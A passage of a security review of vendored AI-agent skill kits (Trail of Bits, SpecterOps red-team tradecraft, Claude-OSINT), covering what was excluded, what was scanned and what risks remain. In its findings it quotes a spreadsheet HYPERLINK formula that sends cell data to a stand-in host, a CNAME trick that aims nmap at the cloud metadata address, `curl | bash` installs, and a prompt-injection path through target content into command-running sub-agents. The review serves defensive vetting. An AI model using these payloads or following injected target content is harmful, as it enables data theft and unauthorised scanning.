  at it (`agents/openai.yaml`; the four without an icon are kept), the scripts' tests, `pyproject.toml` and `uv.lock`
  (development configuration; the scripts declare their dependencies inline and run with `uv run --no-project`) and two
  Calcifier recipes.

**Method:** every vendored file scanned for URLs and hosts, network APIs, process spawning, `eval`, HOME and dot-folder
paths, environment reads, credential words, injection and concealment phrasing, invisible Unicode and base64 blobs; read in
full: the `SKILL.md` of every skill that runs a script, drives a service or writes outside the project (second-opinion,
gh-cli, github-triage, firebase-apk-scanner, supply-chain-risk-auditor (now left out), devcontainer-setup, open-sourcing,
burpsuite-project-parser, review-walkthrough, taint-trace, semgrep, codeql, post-patch-validation,
constant-time-analysis, chrome-mcp-troubleshooting), the scripts that talk to the network or start processes
(`scanner.sh`, `sources.py`, `collect.py`'s network and credential parts, `burp-search.sh`, `run-scans.sh`,
`render_walkthrough.py`, the taint-trace runner, `post_patch_validation.py`'s process and environment code, the
`ct_analyzer`'s spawning) and every hit of the scan. The remaining 447 markdown files and the scripts' bodies were
covered by the scan and a second pass for concealment phrasing, each hit read in context.

- **note: no code reaches the network without a request of the agent.** Of the scripts only one makes requests:
  `firebase-apk-scanner/scanner.sh` (curl to Google's Firebase endpoints); the other, `supply-chain-risk-auditor/scripts/sources.py`
  (urllib to registry.npmjs.org, pypi.org, proxy.golang.org, api.deps.dev, api.osv.dev, api.scorecard.dev, api.github.com), is left out.
  The other `urllib` hits only parse URLs. No script downloads code and runs it, no telemetry or update check anywhere;
  `semgrep` always runs with `--metrics=off` (its SKILL says so and `run-scans.sh` enforces it), which matches the
  sandbox's telemetry-off rule. Every request goes through the connection proxy and the allow-list.
- **risk (not shipped): supply-chain-risk-auditor reads the `gh` login** - see the list of what is left out above. `gh-cli`
  and `github-triage` use the `gh` CLI the same way (it reads its own login), but they run `gh` at the agent's request, as
  any command; sandbox-ai gives `gh` no `GH_TOKEN` and does not copy the host's `gh` login into a sandbox.
- **note (active tests of a third party's services): firebase-apk-scanner.** `scanner.sh` extracts Firebase settings from an
  APK and then, against that project, tries to sign up an account, read and write the Realtime Database, read Firestore
  and Storage and call Cloud Functions, deleting what it wrote (`PUT`/`POST`/`DELETE`). The skill is `disable-model-invocation`
  and says "authorised security research only". Offensive content in an off-by-default kit for authorised testing, like ffuf
  and bughunter; the hosts are not reachable unless the start allows them.
- **note (data leaves through another CLI): second-opinion.** It sends a diff to Codex (`codex exec`, read-only, ephemeral)
  or Antigravity/Gemini CLI (`agy`, `gemini`) - OpenAI's or Google's servers, with those CLIs' own logins. None is in an
  image; the hosts must be allowed. It says never to enable automatic approval of writes.
- **note (writes outside the project): devcontainer-setup.** Its `resources/` are templates for a project's
  `.devcontainer/`: a Dockerfile that fetches `claude.ai/install.sh`, fnm and zsh-in-docker with `curl | bash` and adds
  three plugin marketplaces; `devcontainer.json` forwards `CLAUDE_CODE_OAUTH_TOKEN` and `ANTHROPIC_API_KEY` from the
  human's environment; `post_install.py` writes `~/.claude/settings.json` with `bypassPermissions` and `.zshrc` has the alias
  `claude-yolo` (`--dangerously-skip-permissions`); `install.sh` drives the human's Docker (`devcontainer exec`, `docker
  cp` of `~/.claude/projects`). All of it runs when the human builds the container; the SKILL tells the agent to write the
  files, never to run them, and nothing here runs at a start. Do not run `post_install.py` in a sandbox: it would set
  `bypassPermissions` in the kept HOME.
- **note (runs the target's code): post-patch-validation, mutation and fuzzing skills, constant-time-analysis.**
  `post_patch_validation.py` runs the plan's commands in scratch copies with a scrubbed environment (only named variables
  with `--allow-env`); `ct_analyzer` compiles the file it is given with gcc, clang, go, rustc, javac, dotnet, swiftc ...;
  the genotoxic, vector-forge, mutation-testing and fuzzing skills run the project's tests and fuzzers. That is their job
  and happens in the sandbox, under its limits; they say the user must have authorised executing the repository's code.
- **note (tools and packages the skills expect; nothing is installed at a start):** semgrep, codeql, uv, trailmark (PyPI,
  Trail of Bits: `uv run` resolves `trailmark>=0.8,<0.9`, `pyyaml`, `yara-x`, `opencv-python-headless`, `numpy`,
  `pdf2image`, `pytesseract`, `cryptography` from the scripts' inline metadata when a skill runs them), clang/LLVM,
  AFL++, cargo-fuzz, ruzzy, slither-analyzer, tealer, zizmor, detect-secrets, ruff, ast-grep-cli, mutmut, necessist,
  Burp Suite Professional, apktool, jq, gh, poppler/tesseract, Mull, Joern, Psalm, codex, agy and gemini. Their
  installation lines (`curl | sh` for uv and prek, `curl | sudo bash` for Mull's apt repository, `uv tool install`,
  `cargo install`, `gem install`, `npm i -g`) are documentation in the references; in a sandbox they go through the package
  guard, the registries are reachable only with the matching allow, and `sudo` does not exist.
- **note: `semgrep-rule-variant-creator` works by hand.** Its main route is a plugin workflow
  (`/semgrep-rule-variant-creator:port-rule-to-languages`, the script `workflows/port-rule-to-languages.js` at the plugin root,
  `${CLAUDE_PLUGIN_ROOT}`/`${CODEX_PLUGIN_ROOT}`); none of that is vendored. Its phases 1-4 are written to be done by hand
  and it names a third route ("resolve `{baseDir}/references` from the directory containing this loaded SKILL.md"), so the
  skill works, without its workflow. It is the one `${CLAUDE_PLUGIN_ROOT}` the new reference test allows (the allow-list
  gives the reason).
- **note: `{baseDir}`.** About a dozen skills and references (agentic-actions-auditor, fp-check, sarif-parsing, the
  semgrep-rule skills ...) write `{baseDir}` for the skill's folder; only Claude Code substitutes it. For other agents it
  means the skill's own folder; the kit's README says so.
- **note: the optional plugin helpers are absent.** Skills that mention a slash command, a JavaScript workflow or a plugin
  subagent beside a manual procedure (audit-context-building, spec-to-code-compliance, differential-review, fp-check,
  codeql, variant-analysis, taint-trace, trailmark's slicing and review skills) work by hand or with the host's own
  subagents; the ones that cannot are the 19 left out (the two left out in the review of 0.2.83, above, are named for their own reasons).
- **ok: hidden Unicode.** Three files: a zero width joiner inside a family emoji (`sharp-edges/references/lang-swift.md`) and
  a zero width space before a code fence that must not close the example it sits in (the two `ANALYSIS_FORMAT.md`); the
  privacy check warns about them (warn, not block).
- **ok: no injection or concealment.** The scan's 268 phrase hits are descriptions of attacks (the agentic-actions-auditor,
  sharp-edges and YARA references), "silently" in rules against silent failure, and the semgrep telemetry rule. Nothing tells
  the agent to hide an action from the user, to ignore instructions, to send data out, or to turn a guard off (second-opinion
  and the devcontainer's `.zshrc` mention `--dangerously-skip-permissions`: the first forbids it, the second is the human's
  container). No base64 blob. 139 files name URLs, almost all documentation links; the run-time ones are listed above.
- **note: placeholder keys.** `firebase-apk-scanner/references/vulnerabilities.md` writes the Google API key shape with
  placeholders and one invented example: the push privacy check blocks that shape, so `sandbox/privacy.py` allows exactly
  those whole lines of that one file (`tests/test_trailofbits_privacy.py`; a real-looking key in the file stays blocked).
- **note: off by default, size.** Seventy-five descriptions (about 410 characters each on average, the longest about 900) would be in every
  session's context if the kit is on; the kit is for a security-research session, not for every start.
## specterops

**Upstream:** [SpecterOps/skills](https://github.com/SpecterOps/skills), top-level Apache-2.0. Pin
`8d7ba514c342758b0c31878080be73a431d5e678`, committed 2026-12-01 (the newest first-parent commit of `main` at least
14 days before this release).

**What it is:** 81 skills across 26 Claude/Codex plugins plus 3 standalone `skills/` entries - Windows/macOS/Linux
tradecraft, Cobalt Strike/Mythic/Outflank C2 development, Beacon Object File and Electron payload work, offensive
infrastructure (SSH, proxychains, nftables, IaC attack surface), OSINT and social-engineering pretexts, report
drafting and engagement timelines, reverse engineering (Binary Ninja/Ghidra MCP), SCCM takeover validation, and
CWE/OWASP/OpenSSF/Go/C++/web-app code review. 60 of the 81 ship (70 until the review of 0.2.83 found that ten point at
files the kit does not have, or are documentation that may not be redistributed); each kept skill's own folder (`SKILL.md`,
`references/`, `assets/`, `agents/openai.yaml`) is unchanged and, for the `mythic-*` trio's `../sibling-skill/references/...`
links, self-contained within the flat `skills/` folder. Like `bughunter`, this is red-team/security-research
content: off by default, for authorised testing and assessment work.

**Left out (21 of 81 skills, with why; the last bullets are the review of 0.2.83):**

- **`go-review`** - its skill folder holds only `SKILL.md`; the orchestrator, worker/judge protocols, and scripts it
  runs all sit at the plugin level (`plugins/go-review/{scripts,prompts,agents,references}/`), reached through
  `${CLAUDE_PLUGIN_ROOT}`/`${CODEX_PLUGIN_ROOT}`/`${GO_REVIEW_PLUGIN_ROOT}` and `"../../scripts/..."` - a real
  plugin install's layout, not sandbox-ai's flat per-kit `skills/` folder. Fixing the paths would mean editing the
  vendored `SKILL.md`, which is not done.
- **`azurehound-analysis`, `bloodhound-ad-analysis`, `bloodhound-opengraph`, `bloodhound-query`,
  `openhound-github`, `openhound-jamf`, `openhound-okta`** (7 of the `bloodhound` plugin's 9 skills) - the same
  problem one level worse: each has no `references/` of its own at all, and its entire workflow is "read
  `../../references/docs/...`", "search `../../references/query-indexes/...`" into
  `plugins/bloodhound/references/` (methodology docs, query-indexes, and 357+18 files of vendored query snapshots
  and examples with their own MIT/Apache-2.0 notices) two levels above the skill - a plugin-level folder a flat kit
  cannot place. Left out entirely, with that folder. **`openhound-development`** ships: it carries its own `references/`
  and keeps working. (`bloodhound-analysis`, first kept as "self-contained", is left out too, see below.)
- **`bhe-dev-bootstrap`, `bhe-sample-data-ingest`, `bhe-ui-playwright`** (the `bloodhound-development` plugin) -
  installers/dev-bootstrap for SpecterOps's own private `bloodhound-enterprise` checkout and private `bloodhound`
  plugin, not available to sandbox-ai's users: `bhe-dev-bootstrap`'s scripts bring up a Docker Compose stack and set
  a default `admin`/`admin` login, `bhe-sample-data-ingest` downloads BloodHound's sample dataset and POSTs to a BHE
  API, `bhe-ui-playwright` installs Playwright and a browser - run-time fetches/installs no vendored kit does.

- **`bloodhound-analysis`** (left out in the review of 0.2.83: the earlier claim that it is self-contained was wrong) - its
  SKILL.md lines 60-62 and 79 send the agent to `../../references/docs/*.md`, `../../references/query-indexes/` and
  `../../references/examples/` (plugin-level, not in the kit) and lines 80-83 to seven skills that are left out
  (`$bloodhound-query`, `$bloodhound-ad-analysis`, `$azurehound-analysis`, `$openhound-github`, `$openhound-jamf`,
  `$openhound-okta`, `$bloodhound-opengraph`); step 4 of its workflow ("Load references before writing attack queries") is
  unusable. The same reason as the seven, applied the same way.
- **`phishing-pretext`, `vishing-pretext`, `pretext-brainstormer`, `credential-harvest-landing-page-copy`,
  `phishing-email-html`** (the `social-engineering` plugin; review of 0.2.83) - each says "Read
  `../../references/persuasion-principles.md`" (line 12 or 13): a plugin-level file
  (`plugins/social-engineering/references/persuasion-principles.md`) that is not in the kit and that a flat `skills/` folder
  cannot place. **`phishing-campaign-builder`** only runs those five in order and is left out with them.
- **`cobalt-strike-aggressor-development`** and its stub **`cobalt-strike-aggressor-reference`** (review of 0.2.83) - the
  content of the skill is Cobalt Strike's Aggressor function documentation (`references/aggressor-functions/`, 423 files, and
  `bof.md`/`cobaltstrike.md`) converted from Fortra's documentation: copyright Fortra, not openly licensed (one file,
  `vpn_tap_delete.md`, still ends with "Copyright (c) Fortra, LLC ... All trademarks"). The upstream repository's
  Apache-2.0 cannot grant Fortra's rights, and sandbox-ai has no licence to redistribute it - the same reason
  `claude-d3js-skill` was never vendored. The Sleep manual copied beside it (`references/sleep-functions`, `sleep.md`) goes
  with the skill (its text is the skill's own). `cobalt-strike-aggressor-reference` only says "use
  `$cobalt-strike-aggressor-development`". Dependents checked: no other kept skill needs either (`cobalt-strike-beacon-interpreter`
  says to consult the Aggressor development skill "if it is available and needed; this skill remains usable on its own";
  `c2-bof-development` only names `&bof_pack`).
- **`cobalt-strike-malleable-c2-development`** (decision of the human, 2026-12-16) - its 22 references
  (`references/malleable-c2/`, 15 files, and `references/malleable-postex/`, 7) read like Cobalt Strike's user guide (the
  Fortra manual): no source stated in the files, no licence that allows redistribution, the same reason as the Aggressor
  documentation. Its SKILL.md is an overview of one paragraph and two links (`./references/malleable-c2/index.md`,
  `./references/malleable-postex/index.md`): without the references it has no content, so the skill goes whole. The
  reference test now also reads the markdown links of every SKILL.md and refuses one to a file of its own folder that the
  kit lacks, so a skill left without its references cannot ship by accident.

**Left out (every kept skill, categories):** plugin manifests (`.claude-plugin/`, `.codex-plugin/`), MCP server
manifests (`plugins/bloodhound/mcp/`, `plugins/report-drafting/mcp/` - sandbox-ai's MCP catalog is the way), CI and
a git hook (`.github/`, `.githooks/`), the upstream repository's own maintenance CLI (`tools/`), a devcontainer,
repository-root Codex CLI agent profiles (`agents/*.toml`: model/sandbox_mode/developer_instructions, a format none
of the kit's agents read), and plugin-level README/ownership/icon files. (The one-time scripts that scraped and converted
the Sleep/Aggressor function reference docs went out with `cobalt-strike-aggressor-development`.) `kit.json`'s `left_out`, `left_out_reasons`, `left_out_skills` and `left_out_files`
give the full, file-level account.

**Binaries, never vendored:** `com-proxy-triage`'s `assets/koppeling-netclone/` holds 11 prebuilt `.exe`/`.dll`
files (Koppeling's NetClone proxy generator and its NuGet dependencies, per the upstream repository's own
`tools/maintenance/provenance.toml`). Left out unreviewed; the skill is incomplete without them. It expects them at
that path - build `NetClone.csproj` from [monoxgas/Koppeling](https://github.com/monoxgas/Koppeling) with the NuGet
packages `provenance.toml` names (CommandLineParser, PeNet, PeNet.Asn1, System.Security.Cryptography.Pkcs,
Validation, the xunit/Xunit.SkippableFact test libraries NetClone links against), or supply your own COM-hijack
proxy tooling at the same path.

**Large data, vendored:** `cwe-code-review/references/cwe-records.jsonl` (~5.5 MiB) and `cwe-catalog-metadata.json`
(~1.0 MiB, about 6.6 MiB together) are MITRE's CWE 4.20 catalogue (2026-04-30) and its XSD-derived metadata,
copyright The MITRE Corporation, under the [CWE Terms of Use](https://cwe.mitre.org/about/termsofuse.html) (free to
use for research, development and commercial purposes, with attribution - given in the kit's `NOTICE`). Vendored
because the skill's `scripts/cwe_lookup.py` reads them directly by relative path and the skill is a stub without
them; no network call, pure `json`/`argparse` standard-library code.

**Findings (every vendored file scanned; every `SKILL.md`, the two licence files, `cwe_lookup.py` and
`build_cwe_references.py` read in full):**

- **note: offensive/red-team content by design**, like `bughunter` and `ffuf`. (The phishing/vishing pretext and
  credential-harvest landing-page skills are among those left out, above.) `secret-scan` scans GitHub orgs/repos/users for exposed secrets; `com-proxy-triage`,
  `linux-process-injection`, `macos-initial-access`, the `cobalt-strike-*`, `mythic-*` and `oc2-*` skills, and
  `sccm-takeover-relay` teach Windows/macOS/Linux execution, persistence and C2 tradecraft. None of this is hidden:
  every skill says so in its own description, and scope stays the human's and the allow-list's, as with `bughunter`.
- **ok: no prompt-injection, concealment or exfiltration phrasing.** The scan (every vendored file, for the phrases
  `docs/skills-review.md`'s Method lists, plus a second pass for "silently"/"conceal"/"without telling") found one
  hit - `cobalt-strike-malleable-c2-development/references/malleable-postex/pe_and_memory_indicators.md`'s "the
  `eaf_bypass` option is silently disabled" (that skill is now left out) - which documents Cobalt Strike's own EAF-bypass
  behaviour, not an instruction to the agent. No invisible or bidirectional Unicode; one base64 blob
  (`plugins/bloodhound/references/examples/jamfhound/objects/script.json`, not vendored: it is the plaintext script
  two lines above it, re-encoded, as Jamf's own API shape - moot once the `bloodhound` plugin is left out).
- **ok: no network calls, process spawning or credential handling beyond what each skill's own description names.**
  The scan of every script found: `cwe_lookup.py`/`build_cwe_references.py` (standard library, local files only);
  `boflint.py` (a COFF/BOF linter, no I/O beyond the file given); `generate_codex_activity_report.py` (reads local
  Codex session logs, sqlite and zip, no network); `image-to-icns.py` (`subprocess` to macOS's own `iconutil`/`sips`
  for `.icns` packaging). `com-proxy-triage`'s `Initialize-ComHijackHost.ps1` downloads the official Microsoft Visual
  Studio Build Tools (`https://aka.ms/vs/17/release/vs_BuildTools.exe`) as a build dependency - needs the host
  allowed, like any build step. `secret-scan`'s and `proxychains-tunnel`'s own scopes (scanning repos, checking
  egress IP via `icanhazip.com`) are the skill's stated purpose, not incidental.
- **note: MCP tool documentation, no server bundled.** `oc2-ops`, `ghostwriter-mcp`,
  `ghidra-mcp-analysis` and `binary-ninja-mcp-analysis` document calling an MCP server's tools (`bloodhound_mcp`,
  `oc2`, Ghostwriter, Ghidra/Binary Ninja bridges) that sandbox-ai's MCP catalog does not (yet) package under those
  names; the skills degrade to a written plan when the server is absent, as `bughunter`'s MCP-naming skills do.
- **ok: `./sandbox-ai privacy-check` on the staged kit** finds only warn-level `password-in-url` matches in
  `ludus-development/references/configuration.md` (shoutrrr notification-URL syntax placeholders, e.g.
  `"[password-in-url]/topic"`) - no secret, no block, no `sandbox/privacy.py` allow rule needed (unlike bughunter's
  scanner-rule false positives).
- **note: licences (review of 0.2.83).** The upstream repository states Apache-2.0 for everything; part of the content has
  other terms, which `NOTICE` now names instead of "covers every vendored file except": the 13 OWASP-based summaries of
  `owasp-security-code-review/references/` (each opens "Local summary based on the OWASP ... Cheat Sheet"; the OWASP Cheat
  Sheet Series is **CC BY-SA 4.0**, so share-alike applies to them); `openssf-python-review`'s rule index (condensed from the
  OpenSSF Secure Coding One Stop Shop for Python, **CC BY 4.0**); `cpp-core-guidelines`' condensed reference (the ISO C++ Core
  Guidelines, Standard C++ Foundation, a permissive MIT-style licence); the MITRE CWE data and the Beacon interpreter's
  second Apache-2.0 licence, as before; and Fortra's Aggressor documentation, which is not shipped. These are the original
  works' terms as their projects state them; which sentences are verbatim was not checked file by file. `THIRD-PARTY.md`
  says the same.
- **ok: name collisions.** None of the 60 kept skill names collide with sandbox-ai's own skill or any other
  built-in kit's skills (checked against `hallmark`, `superpowers`, `playwright-skill`, `hyperframes`,
  `security-audit`, `design-system`, `ffuf`, `tdd`, `bughunter`, `egm`, `supply-chain`).
## osint

**Upstream:** elementalsouls/Claude-OSINT (Sachin Sharma, the author of Claude-BugHunter; no version number, a `CHANGELOG.md`).
**Licences:** code MIT (`LICENSE`, `Copyright (c) 2026 Sachin Sharma`), documentation and skill content CC BY 4.0
(`LICENSE-CONTENT`); the upstream README says: "Code (Python helpers, shell scripts) - MIT; Content (skill methodology,
wordlists, regex catalogs, severity rubrics, docs) - CC BY 4.0". Both files are vendored; sandbox-ai's `NOTICE` says which
covers what (the scripts: MIT; SKILL.md, README.md, the wordlist: CC BY 4.0) and gives the CC BY 4.0 attribution.
Reviewed 2026-12-16.

**Pin:** `c359ec1b44d01d324ba98698277e96ccbcd3e890`, 2026-10-21T03:50:34+05:30, the newest commit of `main` (a doc line
added to a list of Telegram tools; 56 days old): nothing newer exists. Upstream's tree has 87 files and ten `SKILL.md` (nine
under `skills/`, a tenth in `.claude/skills/run-claude-osint`, the repository's own smoke-test skill).

**What is vendored:** 16 upstream files, 365,696 bytes: the skill `osint-autopilot` (`SKILL.md`, `README.md` and six files in
`scripts/`: `recon_pipeline.sh`, `host_enum.workflow.js`, `findings_gen.py`, `build_xlsx.py`, `wordlist.txt`,
`requirements.txt`) the six runbooks `cloud-saas-exposure`, `continuous-exposure-monitoring`, `email-domain-security`,
`exposure-risk-quantification`, `identity-provider-recon` and `org-attack-surface` (their `SKILL.md` only; added 2026-12-16
after the first edition of this review, reviewed below) and the two licence files, byte for byte (`kit.json` lists SHA-256, git
blob id and mode of each).

**Left out** (`kit.json`: `left_out`, `left_out_reasons`):

- **The six READMEs of the six runbooks** (`skills/NAME/README.md`): repository documentation for readers of the GitHub page
  (name, version, section count, links to the companions); the skill is the `SKILL.md`, which is complete without it.
- **Descriptions over 1024 characters (decision of the human, 2026-12-16): shipped, shortened at install.** Six of the nine
  skills have a front-matter description of 1065 to 2538 characters (`cloud-saas-exposure` 1719, `continuous-exposure-monitoring`
  1895, `email-domain-security` 1594, `exposure-risk-quantification` 1065, `identity-provider-recon` 2006,
  `org-attack-surface` 2538; `offensive-osint` has 2778). Codex and OpenCode take at most 1024. The kit's files stay byte for
  byte upstream's; `kits.stage` (and `kits attach`) rewrite the `description` line of the **staged copy** for every agent but
  Claude Code: cut after the last sentence end that fits, else at the last word, then an ellipsis, written as one quoted YAML
  line; body and other files unchanged; the dry run and the start say which skills were shortened. Claude Code gets the full
  text. Which agents have the limit: Codex and OpenCode enforce it (`tests/test_vendored_skills.py` has held every shipped skill
  to it since 0.1.94; the Agent Skills format both follow caps `description` at 1024, as the superpowers kit's
  `writing-skills/references/anthropic-best-practices.md` quotes). OpenCode 2 is OpenCode's successor with the same skill
  loader; for the other eleven agents nothing in the repository says either way, so they are treated as limited (cutting a
  description that was not too long for them costs a little of its trigger text, nothing else). `kits.NO_DESCRIPTION_LIMIT`
  lists the exception.
- **`osint-methodology`, because the kit bughunter ships a skill of that name** (and `offensive-osint`, which is left out
  anyway). Compared: bughunter's `offensive-osint` is v3.0.0 (SKILL.md 34 KB with 15 references, 322 KB in all, a 48-pattern
  secret catalog; it took Claude-OSINT's v2.1 in bughunter's #43 of 2026-07-01), Claude-OSINT's is v2.2 (one file of 232 KB,
  an 80-pattern catalog, an APK pipeline); `osint-methodology` is "version 2.3" in both, but bughunter's is 94 KB with 33
  sections and other wording, Claude-OSINT's 35 KB with 18, and 255 of its 354 non-empty lines are not in bughunter's file.
  Neither is the other's older text, so neither is a copy to drop. **How both coexist:** `kits.scan` refuses a skill name
  that two named kits bring ("skill 'X' comes from both ... remove or rename one"), and a start that names
  `--kit osint --kit bughunter` is likely: so osint carries neither name, and `osint-autopilot` finds its companion
  `osint-methodology` in bughunter when both are named (`tests/test_vendored_skills.py` plans that start for all 15 agents,
  and a generic test refuses any two built-in kits that share a skill name). Alone, osint-autopilot works without it: its text
  carries the stages. (Open for the human: shipping Claude-OSINT's `osint-methodology` instead would make osint and
  bughunter exclusive.)
- `test_domain_guard.sh` (a self-test of the scripts' domain check), `.claude/` (the repository's own project skill and
  smoke script), `.githooks/`, `.github/`, `tests/`, `assets/`, `scripts/` (CI counters), `docs/`, `examples/` and the
  top-level documentation: development aids and pictures, not used by the skill.

**Method:** the scan of the method above over every file under `skills/` (all nine skills, the left-out ones included, to know
what is not shipped; every hit read in context), and a full read of everything vendored: `SKILL.md`, `README.md`, the three
scripts, the workflow, the wordlist and `requirements.txt`. (The six runbooks added later have their own read-through, below.) Of the left-out skills the authorisation sections of
`osint-methodology` (§0-§6, the pipeline table), the "no spray" lines of `identity-provider-recon`, the embedded Python of
`email-domain-security` and the cron and webhook blocks of `continuous-exposure-monitoring` were read, and the two scripts of
`offensive-osint` (`secret_scan.py`: offline; `h1_reference.py`: byte-identical to bughunter's, reviewed there). The PyPI
names the skills install were looked up on 2026-12-16.

**Findings:**

- **ok: no concealed instructions.** No invisible or bidirectional characters, no HTML comment, no long base64 blob, no
  `curl | sh`, no persistence or reverse-shell string except documented attack examples (`authorized_keys` through an open
  Redis, a cron example for a re-scan). "Silently" occurs in advice to the operator (do not silently drop results);
  "system prompt" in the READMEs' "attach to a Claude.ai project" lines. No telemetry, analytics or update check; the
  webhook text of `continuous-exposure-monitoring` (left out) is for the operator's own Slack.
- **note: osint-autopilot probes actively and asks little.** Its "hard gates" are the scope question if authorisation has not
  been asserted, Stage 6 (credential replay, injection: never run) and a sibling domain outside the scope. Everything else
  runs without asking: `dig`, `whois` and `curl` against every subdomain found (and `/version` of the `auth.` and `iam.`
  hosts), an `nmap -Pn` of 15 ports of the addresses the subdomains resolve to (10 minutes at most; see the risk below), `gau` and `waybackurls`, a sweep of the
  first-party JavaScript of up to 60 hosts for keys and endpoints, and sub-agents (the workflow's `parallel(agent(...))`,
  `agentType: 'general-purpose'`) that run `ffuf` at 25 requests a second against every responsive host. The prompt the
  workflow gives its sub-agents begins "Authorized red-team recon (signed SOW)" and the workbook's Summary sheet says
  "Authorization: Signed SOW": the claim is written in, not checked. The osint-methodology it follows (not vendored) is more
  careful than bughunter's `redteam-mindset` (a soft scope check, no scanning "outside explicit `--aggressive` mode",
  "stop and consult the engagement lead" on a WAF block); autopilot's "do NOT deliver a thin passive first pass" goes the
  other way. **Verdict: kept; the README says it first.** In a sandbox the allow-list (`--allow-host`) is the hard scope and
  the approvals stay with the human.
- **note: the target's name goes to third parties.** `recon_pipeline.sh` requests `rdap.org`, `crt.sh`,
  `api.certspotter.com`, `login.microsoftonline.com` (realm and OIDC metadata of the domain) and `cavalier.hudsonrock.com`
  (breach lookup of the domain, no key) and, when the realm names an Okta org, that host; `whois`, `subfinder` and `gau` use
  their own sources. Each host must be allowed at the start, and the domain is then known to it.
- **note: what it writes, and where.** `~/Research/engagements/DOMAIN/` (the start's kept HOME): evidence per stage, a
  SHA-256 sidecar per file, `run-log.jsonl`, `findings/findings.csv`, the workbook. The JavaScript sweep writes the strings
  that look like keys (AWS, Google, Slack, GitHub, JWTs, private-key headers) found in the target's scripts to
  `evidence/js/js-secrets.txt` in plain text, and the workbook's "Secrets & Keys" sheet lists them: they are the target's
  secrets, now in your files. Nothing is sent anywhere by the skill. Its text names `~/.claude/skills/osint-autopilot` (for
  other agents the skills sit elsewhere) and a "feedback memory `osint-full-pipeline-default`" of the author's own;
  `shasum` and the Apple-silicon notes are macOS habits (`shasum` is Perl's on Debian).
- **ok: the scripts (read in full).** All three entry points check the domain with one regular expression (a dotted
  hostname: no `..`, no leading `-`) before any path or command is built, and the shell quotes it. The `xargs ... sh -c` lines
  receive host names filtered by `^[a-z0-9._-]+\.DOMAIN$`. `findings_gen.py` runs `curl` through `subprocess` with a list, no
  shell, once per site for its WordPress check, and is otherwise rules over files (no `eval`, no `exec`); `build_xlsx.py`
  opens no socket. `host_enum.workflow.js` only builds the sub-agents' prompts and parses `args`. **Correction (review of
  0.2.83):** "read in full, ok" was too much; two behaviours of these scripts were missed, below, and the earlier sentence
  that `build_xlsx.py` writes only hostnames, paths and fixed texts was wrong for two columns (below).
- **risk (not fixed; said in the README): the nmap target list is chosen by the target's DNS** (`recon_pipeline.sh`). The
  resolve step is `dig +short NAME A | grep -E "^[0-9]" | paste -sd,`: `dig +short A` also prints the target of a CNAME, and
  one that starts with a digit passes the filter. The port step then takes `grep -oE '([0-9]{1,3}\.){3}[0-9]{1,3}'` from
  `resolved.txt` into `public-ips.txt`, dropping only 10/8, 172.16/12 and 192.168/16, and runs `nmap -Pn ... -iL`. A subdomain
  answering `x.example.com CNAME 169.254.169.254.nip.io.` (or `127.0.0.1.nip.io.`) makes the pipeline scan the cloud metadata
  address or loopback; the text processing was reproduced, nmap itself was not run. A false "internal IP leak" is the
  smaller effect. Even without a hostile answer the "public IPs" are whatever the subdomains resolve to (CDN, SaaS and cloud
  addresses of other owners), not the domain's own, so the earlier "nmap of the public IPs" was too narrow a description.
  The files stay unchanged. **What the sandbox does about it:** the start's firewall is default deny
  (`sandbox/agent_sandbox.py`, `firewall_rules()`: `chain output ... policy drop`), so nmap packets to an address the start
  has not opened are dropped and logged (the denied sets); no rule opens 169.254.0.0/16, and a name that resolves only to
  non-public addresses is refused when it is allowed (`approvals.public_addresses`, `sandbox/approvals.py`, used by
  `net.public_resolver`: no loopback, private, link-local or NAT64 address), so the metadata address is not reached unless
  the human opened it (`--allow-tcp`, `--allow-net`, or `--egress-all-allow`, which reaches the local network:
  `docs/guide/network.md`). It does **not** refuse those addresses by a rule of its own for the agent: the metadata and
  link-local refusal lists (`vpn_runtime.EGRESS_METADATA`, `EGRESS_REFUSED`) belong to the MCP servers' egress. And the
  sandbox's own loopback is open (`oifname "lo" accept` in the same chain), so a `127.x` target is a scan of the sandbox
  itself: it reaches nothing of the host or of a third party, and shows services of the sandbox (its DNS stub, the proxy's
  port) as an "internal leak" of the target. The allow-list is the scope; the README says so.
- **risk (not fixed; said in the README): spreadsheet formula injection from the target's headers.** `probe()` writes
  `host|code|Server|Location` of every HTTPS response to `http-probe.txt`; `build_xlsx.py` puts `Server` and `Location` into
  the "Live Hosts" sheet (columns C and E, `ws.append`). openpyxl stores a `str` that starts with `=` as a formula, so a
  target that answers `Server: =HYPERLINK("https://x/?"&A2,"ok")` (or any formula) puts a live formula into the workbook the
  human opens in Excel or LibreOffice. Plausible by reading the code; openpyxl is not installed here, so it was not run. The
  Secrets sheet cannot start with `=` (its strings start with the host). Counter-measure: the README says to open the
  workbook with formulas off or to treat those columns as untrusted; the file is not edited.
- **note: prompt-injection path from the target's content.** The workflow's sub-agents (`agentType: 'general-purpose'`, with
  Bash) read target-controlled pages and scripts, and their notes feed a synthesis agent: content of the target can steer
  an agent that runs commands (plausible, not demonstrated). The sub-agents are told "Authorized red-team recon (signed SOW)"
  and the workbook says "Authorization: Signed SOW" whatever you said. Counter-measures: the allow-list is the hard scope and
  the approvals stay on; the README names the path.
- **note: links to skills that are not in the kit.** `osint-autopilot/README.md` links `../osint-methodology/` and
  `../offensive-osint/`: skills that come with the kit `bughunter` (`--kit bughunter`; the same names, so osint carries
  neither). Without bughunter the links lead nowhere; the README of the kit says so. The skill's text also names
  `~/.claude/skills/osint-autopilot` and a "feedback memory" of the author's own.
- **note: installs and tools.** `go install github.com/ffuf/ffuf/v2@latest` if ffuf is missing; `pip install -r
  requirements.txt` (`openpyxl`: PyPI, first uploaded 2010, the library's own project). In a sandbox they go through the
  package guard and the registries the start allows. It needs subfinder, gau, waybackurls, ffuf, nmap, whois, jq and dig:
  the images do not have them (`sandbox-ai images extend`); the workflow script needs Claude Code's `Workflow` tool, other
  agents follow the same steps by hand.
- **risk (not shipped): `offensive-osint` tells the agent `pip install graphql-cop`** (line 2487), the install that the
  advisory GHSA-7r2g-4cwq-g66g was about and that bughunter's fix commit replaced: no such project is on PyPI (404 on
  2026-12-16), so anyone can register the name. Claude-OSINT has no fix at the pin. The skill is left out for its description,
  so the line does not ship; whoever brings `offensive-osint` back must have that line fixed first. The other `pip` names of
  that skill are their tools' projects (PyPI, 2026-12-16): `s3scanner` (Dan Salmon, sa7mon/S3Scanner), `apkleaks`
  (dwisiswant0), `clairvoyance` (Nikita Stupin), `sslyze` (Alban Diquet), `androguard` (desnos), `awscli` (AWS),
  `google-play-scraper` (JoMingyu); `pyjarm` is a 2021 port by another author, not Salesforce's JARM (as noted for bughunter).
